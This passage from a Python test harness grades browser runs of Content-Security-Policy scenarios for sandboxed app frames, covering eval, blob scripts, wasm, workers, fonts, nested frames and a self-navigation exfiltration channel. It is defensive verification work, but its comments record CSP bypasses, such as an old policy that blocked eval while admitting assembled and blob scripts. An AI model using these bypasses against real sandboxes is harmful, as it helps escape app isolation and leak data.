        except Exception:
            pass
        for s in servers:
            s.shutdown()

    return verdict(results)


def verdict(results):
    """What the run establishes, and the exit code. The control decides first."""

    def r(sid, probe):
        for p in results.get(sid, {}).get("probes", []):
            if p["probe"] == probe:
                return p["result"]
        return "missing"

    def engine_allows(probe):
        """What the engine itself gives `probe` with NO policy (the S4 control):
        the most a policy can keep. A check of *does our policy take this away*
        wants this, not a constant — `B-290` is an engine refusal no policy of
        ours causes or cures."""
        return "allowed" if r("S4", probe) == "allowed" else r("S4", probe)

    def blocked_by(sid, directive):
        """Did the engine report a violation of `directive` in this scenario?

        **The violation event is the direct evidence, and for two of the probes
        it is the ONLY evidence that means anything.** A `@font-face` whose
        bytes do not parse fails to load whether or not CSP allowed the fetch,
        and a nested frame that never posts could have been blocked or could
        have been slow. Reading the engine's own report of *which directive
        did it* is what keeps those two apart — the same rule the module doc
        states for a census: a failure is not a cause.
        """
        return [
            v
            for v in results.get(sid, {}).get("violations", [])
            if directive in (v.get("directive") or "")
        ]

    print("\n=== VERDICT")
    fails = []

    # 0. The control. Nothing above it means anything if this is not 'allowed'.
    ctl = r("S4", "fetch-C")
    print(f"  control (S4 unpoliced fetch to C): {ctl}")
    if ctl != "allowed":
        print(
            "  ⛔ INCONCLUSIVE — an UNPOLICED frame could not reach origin C either, so "
            "every 'blocked' in this run is the rig, not the policy. Fix the rig."
        )
        return 2

    checks = [
        ("S1 default denies connect", r("S1", "fetch-C"), "blocked"),
        ("S1 default denies image", r("S1", "img-B"), "blocked"),
        ("S1 default denies media", r("S1", "media-B"), "blocked"),
        # ⭐⭐ THE arm of this run since amendment 1: the payload's own script,
        # admitted by a hash THIS HOST computed, in a real engine. If it reds,
        # the pinned floor serves blank apps — and the three implementations
        # that agree on the digest offline all agree about the wrong thing.
        ("S1 the PINNED floor still runs the payload's own script", r("S1", "inline-script"), "ran"),
        ("S1 floor keeps blob images", r("S1", "img-blob"), "allowed"),
        # ⭐ Amendment 1's class, both routes. A release that declared nothing
        # may not assemble code: not from a string into a `<script>`, and not
        # from a blob. These are the arms the OLD floor admitted (S10).
        ("S1 the floor DENIES a script assembled from a string", r("S1", "inline-injected"), "blocked"),
        ("S1 the floor DENIES a script loaded from a blob", r("S1", "script-blob"), "blocked"),
        # ⛔ R5, 2026-11-03: these two were "floor keeps …" until §5.1 gave them
        # a vocabulary. A release that declared nothing gets NEITHER, and S9 is
        # the arm that says the declaration turns them back on.
        # ⚠ Judged on `wasm-run` since 12-06 (g), `B-291`: WebKitGTK admits
        # `compile` and `new Module` under the floor and refuses the INSTANCE —
        # a module that cannot be instantiated runs nothing. Firefox refuses at
        # compile, so the same arm is `blocked` on both. `compile` is printed in
        # the B-291 line, not judged.
        ("S1 the floor DENIES running wasm to a release that did not ask", r("S1", "wasm-run"), "blocked"),
        ("S1 the floor DENIES a blob worker", r("S1", "worker-blob"), "blocked"),
        # ⚠ **This arm INVERTED on 2026-11-03** (amendment 1). A `blob:`
        # AudioWorklet module is `script-src blob:`, which the amendment rules
        # IS `eval` — so a release that declared nothing no longer gets it, and
        # the 27 bundles that record keep it through the dated legacy cutover
        # (S9) until the catalog can declare. `A-111` is the open question.
        ("S1 the floor DENIES a blob AudioWorklet module", r("S1", "worklet-blob"), "blocked"),
        ("S1 floor keeps a fetch of own bytes", r("S1", "fetch-blob"), "allowed"),
        ("S2 a granted origin is reached", r("S2", "fetch-B"), "allowed"),
        ("S2 an ungranted origin is not", r("S2", "fetch-C"), "blocked"),
        ("S2 a connect grant is not an image grant", r("S2", "img-B"), "blocked"),
        # ⭐⭐ S6 — the desktop delivery. Each of these was MEASURED LOST under
        # the shell policy as shipped before 2026-11-01, in Firefox 149: the
        # frame's own floor grants them and the page's policy did not, so the
        # intersection revoked them in the desktop app and nowhere else. There
        # is nothing to decide here, which is why they are checks and not
        # questions like S3 — the shell is ours.
        ("S6 the shell still runs the app at all", r("S6", "inline-script"), "ran"),
        ("S6 the shell keeps blob images", r("S6", "img-blob"), "allowed"),
        # ⚠ S6 now runs the CUTOVER policy, which is what the live corpus gets.
        # These two therefore still read "keeps": the frame grants them, and the
        # question is only whether the shell takes them away again.
        ("S6 the shell keeps wasm WHEN THE FRAME GRANTS IT", r("S6", "wasm-run"), "allowed"),
        ("S6 the shell keeps a blob worker WHEN THE FRAME GRANTS IT", r("S6", "worker-blob"), "allowed"),
        # ⚠ Against the ENGINE'S OWN control (S4, no policy at all), not a
        # constant: WebKitGTK refuses a blob worklet module in an opaque frame
        # whatever the policy (`B-290`, decided: no widening). The subject here
        # is whether OUR policy takes one away, and S4 is what there is to take.
        ("S6 the shell keeps blob audio worklets (as far as the engine allows, S4)",
         r("S6", "worklet-blob"), engine_allows("worklet-blob")),
        ("S6 the shell keeps a fetch of own bytes", r("S6", "fetch-blob"), "allowed"),
        # …and it must still DENY what the floor denies. A repair that widened
        # the shell until the frame could reach the network would have traded
        # the defect for a worse one, and this is the line that would catch it.
        ("S6 the shell does not grant the network", r("S6", "fetch-C"), "blocked"),
        ("S7 a grant still reaches its origin on the desktop", r("S7", "fetch-B"), "allowed"),
        ("S7 and an ungranted origin still does not", r("S7", "fetch-C"), "blocked"),
        # ⭐ The code axis, both arms. The DENIAL is the load-bearing one: it is
        # what the other 50 bundles are protected by, and it is the assertion
        # that would have to be deliberately deleted.
        ("S1 the floor DENIES a runtime-string eval", r("S1", "eval-string"), "blocked"),
        ("S8 a declared app (x-eval) MAY eval", r("S8", "eval-string"), "allowed"),
        # …and the grant is the SHAPE, which is what amendment 1 says it is:
        # a declaring release may also assemble a script and load one from a
        # blob. Three arms for one capability, which is the point.
        ("S8 a declared app MAY assemble a script", r("S8", "inline-injected"), "allowed"),
        ("S8 a declared app MAY load a blob script", r("S8", "script-blob"), "allowed"),
        ("S8 and the eval grant is not a network grant", r("S8", "fetch-C"), "blocked"),
        # ⭐ S9 — the other two words, and the posture the live 52-app corpus
        # runs under. If either of these reds, 9 worker apps and 5 wasm apps are
        # dark in production, not in a hypothetical.
        ("S9 a release requiring wasm MAY compile it", r("S9", "wasm-compile"), "allowed"),
        ("S9 a release requiring worker MAY start one", r("S9", "worker-blob"), "allowed"),
        ("S9 and neither is an eval grant", r("S9", "eval-string"), "blocked"),
        ("S9 nor a network grant", r("S9", "fetch-C"), "blocked"),
        # ⭐⭐ The cutover posture IS the production posture, so these four are
        # the arms that say the live 52-app deployment still works after the
        # floor moved: its own scripts run, its worklet loads (27 bundles
        # record through one), and the half the pinning takes away — an
        # assembled script — is gone.
        ("S9 the live corpus's own scripts still run", r("S9", "inline-script"), "ran"),
        ("S9 the cutover keeps the blob AudioWorklet module (as far as the engine allows, S4)",
         r("S9", "worklet-blob"), engine_allows("worklet-blob")),
        ("S9 and it still DENIES a script assembled from a string", r("S9", "inline-injected"), "blocked"),
        # ⛔⛔ S10 — **the measurement behind amendment 1.** Under the floor
        # this host shipped until 2026-11-03, the engine refuses `eval` and
        # admits an assembled script. Same capability, two verdicts: the
        # refusal was about a token, not a boundary. If the second arm ever
        # reads 'blocked' then this scenario has stopped being the old floor
        # and the pair proves nothing.
        ("S10 the old floor refused the eval TOKEN", r("S10", "eval-string"), "blocked"),
        ("S10 …and admitted an assembled script anyway", r("S10", "inline-injected"), "allowed"),
        ("S10 …and a blob script", r("S10", "script-blob"), "allowed"),
    ]
    for name, got, want in checks:
        ok = got == want
        print(f"  {'✅' if ok else '❌'} {name}: {got} (want {want})")
        if not ok:
            fails.append(name)

    # S5 is a QUESTION too, and it decides a shipping sequence rather than a
    # design: is there an interim posture between "wide open" and "deny every
    # app whose publisher has not declared yet"?
    s5_fetch, s5_viol = r("S5", "fetch-C"), len(results.get("S5", {}).get("violations", []))
    print(
        f"  ❓ S5 report-only via <meta> — fetch to C: {s5_fetch}, violations reported: {s5_viol}\n"
        f"       'allowed' + 0 ⇒ a <meta> cannot carry a report-only policy AT ALL: the tag is\n"
        f"         ignored whole, so there is no measure-first mode and no interim posture. The\n"
        f"         choice is enforce or don't, and it has to be a deployment switch.\n"
        f"       'allowed' + >0 ⇒ report-only works: measure real sessions, then flip."
    )

    print(
        f"  ❓ B-290 the recorder worklet's module, by source — no policy (S4): "
        f"blob {r('S4', 'worklet-blob')} · data {r('S4', 'worklet-data')} · served {r('S4', 'worklet-B')}; "
        f"cutover (S9): blob {r('S9', 'worklet-blob')}; cutover + data: (S13): data {r('S13', 'worklet-data')}\n"
        f"       S4 blob 'blocked' ⇒ the ENGINE refuses a blob module in an opaque frame, whatever the policy.\n"
        f"       S13 data 'allowed' ⇒ a `data:` module beside `blob:` is a working road on this engine."
    )

    print(
        f"  ❓ B-291 wasm under the pinned floor (S1, no 'wasm-unsafe-eval'): compile {r('S1', 'wasm-compile')} · "
        f"new Module {r('S1', 'wasm-module-sync')} · instantiate {r('S1', 'wasm-instantiate')} · "
        f"compiled-then-Instance {r('S1', 'wasm-run')}; "
        f"string eval {r('S1', 'eval-string')}\n"
        f"       compile 'allowed' + compiled-then-Instance 'blocked' ⇒ the engine gates wasm at the INSTANCE:\n"
        f"         a release that did not ask can compile a module and never run it. The floor holds.\n"
        f"       compiled-then-Instance 'allowed' ⇒ the floor's wasm denial does not hold on this engine."
    )

    # `AE-2` and `B-67` are QUESTIONS keyed on the violation event, for the
    # reason `blocked_by` states: the load result alone cannot tell a CSP
    # refusal from a font that does not parse or a frame that was slow.
    font_v = blocked_by("S1", "font")
    print(
        f"  ❓ AE-2 a run-time `@font-face` with a `data:` src (pdf-tools' shape) under the "
        f"widened floor — font-src violations: {len(font_v)}, load: {r('S1', 'font-data')}\n"
        f"       0 violations ⇒ `font-src data: blob:` admits it; the AE-2 widening holds.\n"
        f"       ≥1 ⇒ the floor still refuses a local font and `pdf-tools`' fallback path is dark.\n"
        f"       ⚠ `load: blocked` with 0 violations is the EXPECTED reading: the stub's base64\n"
        f"         is not a parseable font, so the load fails for a reason CSP has nothing to do\n"
        f"         with. FALSIFIED 2026-11-03 (Firefox 149): pinning the policy back to\n"
        f"         `font-src 'none'` and re-running produced `violation: font-src blocked data`,\n"
        f"         so this arm does see a refusal when there is one."
    )
    # B-67, read as a PAIR — and **read in S8, not S1**, since 2026-11-03.
    # IADE is the only bundle in the corpus that builds a nested `srcdoc`, it
    # declares `x-eval`, and a declaring release gets the UNPINNED shape: S8 is
    # the policy it actually runs under. The URL arm is the control and says
    # whether this rig can see a frame refusal at all.
    #
    # ⚠⚠ **And the S1 arm now answers a different question, which is the finding
    # of this run:** under a PINNED policy the generated child's own script is
    # not in the hash list, and a local-scheme child inherits the policy — so
    # the child does not run, for a `script-src` reason and not a `frame-src`
    # one. That is amendment 1 being consistent (*"code a payload assembles is
    # eval"*), and it means **a payload that generates documents with scripts
    # needs `eval`**. One bundle does, and it declares it.
    srcdoc, ctl_frame = r("S8", "nested-srcdoc"), r("S8", "nested-url")
    print(
        f"  ❓ B-67 nested frames under `frame-src 'none'`, in IADE's own shape (S8, which\n"
        f"       declares x-eval ⇒ the unpinned script shape) — "
        f"srcdoc child: {srcdoc} · URL child (the control): {ctl_frame} · "
        f"frame-src violations: {len(blocked_by('S8', 'frame'))}\n"
        f"       srcdoc 'allowed' + control 'missing' ⇒ ⭐ `frame-src` governs a URL child and\n"
        f"         NOT an `about:srcdoc` one: IADE's preview frames run, the floor's denial\n"
        f"         costs the corpus nothing, and the rig is demonstrably able to see a block.\n"
        f"       srcdoc 'missing' ⇒ the floor BREAKS IADE: landing x-eval was necessary and not\n"
        f"         sufficient, and the next directive over has to be decided.\n"
        f"       control 'allowed' ⇒ ⛔ this pair is INCONCLUSIVE whatever the srcdoc arm says —\n"
        f"         `frame-src` is governing nothing here and the rig cannot see a frame block.\n"
        f"       ⚠ `onload` is NOT either arm's verdict (srcdoc: {r('S8', 'nested-srcdoc-onload')}, "
        f"url: {r('S8', 'nested-url-onload')}): a refused frame gets `about:blank` and fires it\n"
        f"         anyway. Both arms report by POSTING, which only a child that ran can do.\n"
        f"       ⇒ under the PINNED floor the same child reports {r('S1', 'nested-srcdoc')!r}: a\n"
        f"         generated document's scripts are not the release's scripts, so pinning\n"
        f"         refuses them. A publisher that builds documents declares `eval`."
    )

    # S3 is a QUESTION, not a check: whichever way it comes out is the answer to
    # "does a srcdoc frame inherit the embedder's policy", and both answers are
    # load-bearing for us.
    s3 = r("S3", "fetch-B")
    print(
        f"  ❓ S3 inheritance — frame granted B, page says connect-src 'none': {s3}\n"
        f"       'blocked' ⇒ the embedder's policy NARROWS the frame's: a page CSP we add "
        f"later silently reduces every app's granted reach.\n"
        f"       'allowed' ⇒ it does NOT inherit, and a page policy cannot be our backstop."
    )

    # ── ⛔⛔ the SELF-NAVIGATION arms ────────────────────────────────────────
    #
    # The reading order is forced and it is not the obvious one. `N1` is the
    # CONTROL and it is an arm that must SUCCEED at exfiltrating: if the bytes
    # do not get out with no page policy at all, then this rig cannot observe
    # the channel and every closed verdict below is the rig. Same rule as S4,
    # one directive over.
    def hits(sid):
        return results.get(sid, {}).get("hits", [])

    print("\n=== VERDICT — the self-navigation channel")
    n1_fetch = r("N1", "fetch-C")
    print(
        f"  N1 the app's ordinary road to C (no reach granted): {n1_fetch}  "
        f"← must be 'blocked', or the channel is unmeasured"
    )
    if n1_fetch != "blocked":
        print(
            "  ⛔ INCONCLUSIVE — the frame could reach C by plain `fetch`, so a request "
            "arriving at /exfil says nothing about WHICH road it took. Fix the frame policy."
        )
        return 2
    if not hits("N1"):
        print(
            "  ⛔ INCONCLUSIVE — with NO page policy the frame's self-navigation did not "
            "reach the ungranted origin either, so every 'closed' below is this rig and not "
            "a policy. The channel is either already shut by something unaccounted for, or "
            "the arm is broken. Do not read N2/N3."
        )
        return 2
    print(
        f"  ✅ control holds: the channel is REAL and LIVE — {len(hits('N1'))} request(s) "
        f"reached the ungranted origin from an app granted nothing:\n"
        f"       {hits('N1')[0]}"
    )

    nav_checks = [
        # The fix, both halves. The absent hit is the security property; the
        # violation is the engine naming the directive that did it, which is
        # what keeps "closed" apart from "the arm did not fire this time".
        ("N2 the fix BLOCKS the self-navigation", not hits("N2"), True),
        (
            "N2 …and the engine names frame-src as the cause",
            bool(blocked_by("N2", "frame")),
            True,
        ),
        # ⭐ The asymmetry, measured rather than inferred from reading two config
        # files. If this fails, the desktop was open too and the finding is
        # bigger than the fix.
        ("N3 the DESKTOP delivery was ALREADY closed", not hits("N3"), True),
        # ⭐ What it COSTS. A boundary that also broke in-app routing would be a
        # bad trade, and 0 catalogued apps route this way *today* is not a
        # reason to leave it unmeasured.
        ("N4 a hash router still works under the boundary", r("N4", "hash-routing"), "allowed"),
        ("N4 …and the document survived routing", r("N4", "still-running"), "yes"),
    ]
    for name, got, want in nav_checks:
        ok = got == want
        print(f"  {'✅' if ok else '❌'} {name}: {got} (want {want})")
        if not ok:
            fails.append(name)

    # ⭐ The regression pair, read probe for probe rather than as a summary:
    # this is the half that says the fix costs the 52-app corpus nothing.
    print("\n=== VERDICT — does the page policy narrow the frame's? (S11 vs S1, S12 vs S2)")
    # ⚠⚠ **Only a NARROWING move is a failure here, and that is a property of
    # the mechanism rather than a tolerance.**
    #
    # A page policy intersects with the frame's (S3), so the only thing adding
    # one can do is take a capability AWAY. A probe that moves
    # `blocked → allowed` therefore cannot have been caused by the directive
    # under test — there is no route by which adding a policy grants something —
    # so such a move is rig noise and reading it as a failure would be reading
    # the instrument as the subject.
    #
    # It is not hypothetical: measured 2026-11-04 (Firefox 149), `font-data`
    # reported `blocked` in S1 and `allowed` in S11 under byte-identical
    # policies, while S2/S12 — the same page-policy difference — had it
    # `allowed` both times. The arm's own doc above already says its load result
    # is not evidence (`document.fonts.load` resolves either way, and the stub's
    # base64 is not a parseable font); the `font-src` violation is. So the
    # widening direction is reported and not counted, and the gate stays aimed
    # at the one direction that would mean the trap had sprung.
    LOST = ("blocked", "missing", "no-verdict")
    for base_sid, fix_sid in (("S1", "S11"), ("S2", "S12")):
        names = [p["probe"] for p in results.get(base_sid, {}).get("probes", [])]
        for probe in names:
            a, b2 = r(base_sid, probe), r(fix_sid, probe)
            if a == b2:
                mark, note = "✅", ""
            elif b2 in LOST:
                # The trap: the page policy took something away.
                mark, note = "❌", "  ⛔ NARROWED — the page policy cut this"
                fails.append(f"{fix_sid} {probe} narrowed")
            else:
                mark, note = (
                    "⚠",
                    "  (widened ⇒ not the directive: an intersecting policy "
                    "cannot grant. Rig noise; see the comment.)",
                )
            print(
                f"  {mark} {base_sid}/{fix_sid} {probe:18s} {a} → {b2}{note}"
            )
    # The half of `font-data` that IS evidence, read directly rather than
    # through the load result the arm's own doc disowns.
    for base_sid, fix_sid in (("S1", "S11"), ("S2", "S12")):
        fv = (len(blocked_by(base_sid, "font")), len(blocked_by(fix_sid, "font")))
        ok = fv[0] == fv[1]
        if not ok:
            fails.append(f"{fix_sid} font-src violations moved")
        print(
            f"  {'✅' if ok else '❌'} {base_sid}/{fix_sid} font-src violations "
            f"{fv[0]} → {fv[1]}  ← the arm's real verdict"
        )

    # ── ⛔⛔ the SHIPPED-WORKER arms — APP-25 / APP-28 ───────────────────────
    #
    # A QUESTION, not a check: both answers are implementable and they are
    # different designs, so pinning either as "want" would turn a measurement
    # into a preference. Only the control is a check.
    print("\n=== VERDICT — can a release SHIP a worker as a file? (APP-25 / APP-28)")
    w1 = r("W1", "worker")
    print(f"  control (W1 blob: worker, the shape 9 apps ship today): {w1}")
    if w1 != "allowed":
        print(
            "  ⛔ INCONCLUSIVE — the rig cannot start a worker at all, so every refusal "
            "below is the rig. W2/W3/W4 say nothing."
        )
        return 2
    fails_before = len(fails)
    print(f"  ✅ control holds\n")
    def detail(sid, probe):
        for p in results.get(sid, {}).get("probes", []):
            if p["probe"] == probe:
                return p.get("detail", "")
        return ""

    for sid in ("W1", "W2", "W3", "W4"):
        print(
            f"  {sid}: location.origin={r(sid, 'origin')!r}  "
            f"effective={'REAL' if r(sid, 'storage') == 'allowed' else 'OPAQUE'}  "
            f"worker={r(sid, 'worker')!r}  {detail(sid, 'worker')}"
        )
    print(
        "  ⚠ `location.origin` is NOT the opacity witness — W4 reports a real one while\n"
        "    its effective origin is opaque. `effective` above is same-origin storage,\n"
        "    which throws in an opaque origin and answers in a real one."
    )
    print(
        "\n  ⇒ W3 allowed + W4 blocked ⇒ ⭐ THE DECIDING ANSWER IS 'allow-same-origin':\n"
        "       a shipped worker needs the document's EFFECTIVE origin to be real, so\n"
        "       §5.2's file set cannot be both opaque-sandboxed and run a worker. `worker`\n"
        "       then costs a PER-RELEASE ORIGIN plus `allow-same-origin` — a deployment\n"
        "       requirement (real DNS / a registered scheme), not a code change — and the\n"
        "       isolation argument rests entirely on that origin being release-scoped.\n"
        "     ⇒ W3 allowed + W4 allowed ⇒ the URL-origin is enough: a file set can be\n"
        "       sandboxed AND serve workers, and both of §5.2's MUSTs hold at once.\n"
        "     ⇒ W2 allowed ⇒ an opaque srcdoc document can start a worker from a foreign\n"
        "       origin, which would make the whole file-set design optional for `worker`.\n"
        "     ⚠ Whatever the engines say, OUR policy derivation is a second and separate\n"
        "       limit: `WORKER_SRC_GRANTED` is `blob:` only, so `worker-src` cannot name a\n"
        "       shipped worker's URL at all. These arms splice past it deliberately — the\n"
        "       platform answer and our answer are different findings."
    )
    if len(fails) != fails_before:
        pass

    if fails:
        print(f"\n  {len(fails)} check(s) failed: {', '.join(fails)}")
        return 1
    print("\n  every check passed, and the control holds")
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv))
